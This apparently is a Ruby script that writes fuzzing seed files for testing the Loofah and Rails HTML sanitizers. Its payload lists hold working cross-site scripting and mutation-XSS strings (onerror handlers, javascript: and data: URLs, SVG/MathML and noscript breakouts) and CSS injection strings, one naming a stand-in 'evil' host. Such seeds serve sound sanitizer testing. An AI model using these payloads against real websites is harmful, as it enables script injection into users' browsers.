#!/usr/bin/env ruby
# frozen_string_literal: true

# Curated HTML5/HTML4 mXSS, SVG/MathML foreign-content, and CSS seeds for campaigns/loofah.rb.

require "fileutils"

out_dir = ARGV[0] || raise("usage: gen_seeds.rb OUT_DIR")
FileUtils.mkdir_p(out_dir)

html_payloads = [
  '<p>Hello <b>world</b></p>',
  '<a href="javascript:alert(1)">click</a>',
  '<a href="  &#x09;java&#x0a;script:alert(1)">click</a>',
  '<img src="x" onerror="alert(1)">',
  '<svg><style><img src=x onerror=alert(1)></style></svg>',
  '<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg>',
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  '<math><mi//xlink:href="data:x,<script>alert(1)</script>">',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  '<template><script>alert(1)</script></template>',
  '<table><style><img src=x onerror=alert(1)></style></table>',
  '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
  '<select><style><img src=x onerror=alert(1)></style></select>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data</a>',
  '<div style="background:url(javascript:alert(1));color:red">styled</div>',
  '<!--<img src="--><img src=x onerror=alert(1)//">',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>'
]

css_payloads = [
  "color: red; background: url(https://example.com/a.png);",
  "background-image: url(javascript:alert(1));",
  "width: expression(alert(1)); -moz-binding: url(http://evil/x.xml);",
  "background: u\\72 l(java\\73 cript:alert(1));",
  "@import url('javascript:alert(1)'); /* comment */ color: #fff;"
]

seeds = []
html_payloads.each_with_index do |html, i|
  # Mode 0 (Loofah HTML5), Mode 1 (Loofah HTML4), Mode 2 (Rails sanitizers)
  seeds << [0x00 | ((i % 3) << 2), html]
  seeds << [0x01 | ((i % 3) << 2), html]
  seeds << [0x02 | ((i % 4) << 2), html]
end
css_payloads.each do |css|
  seeds << [0x03, css]
end

seeds.each_with_index do |(flags, body), idx|
  File.binwrite(File.join(out_dir, format("seed_%04d", idx + 1)), [flags].pack("C") + body.b)
end

puts "Generated #{seeds.size} loofah seeds in #{out_dir}"
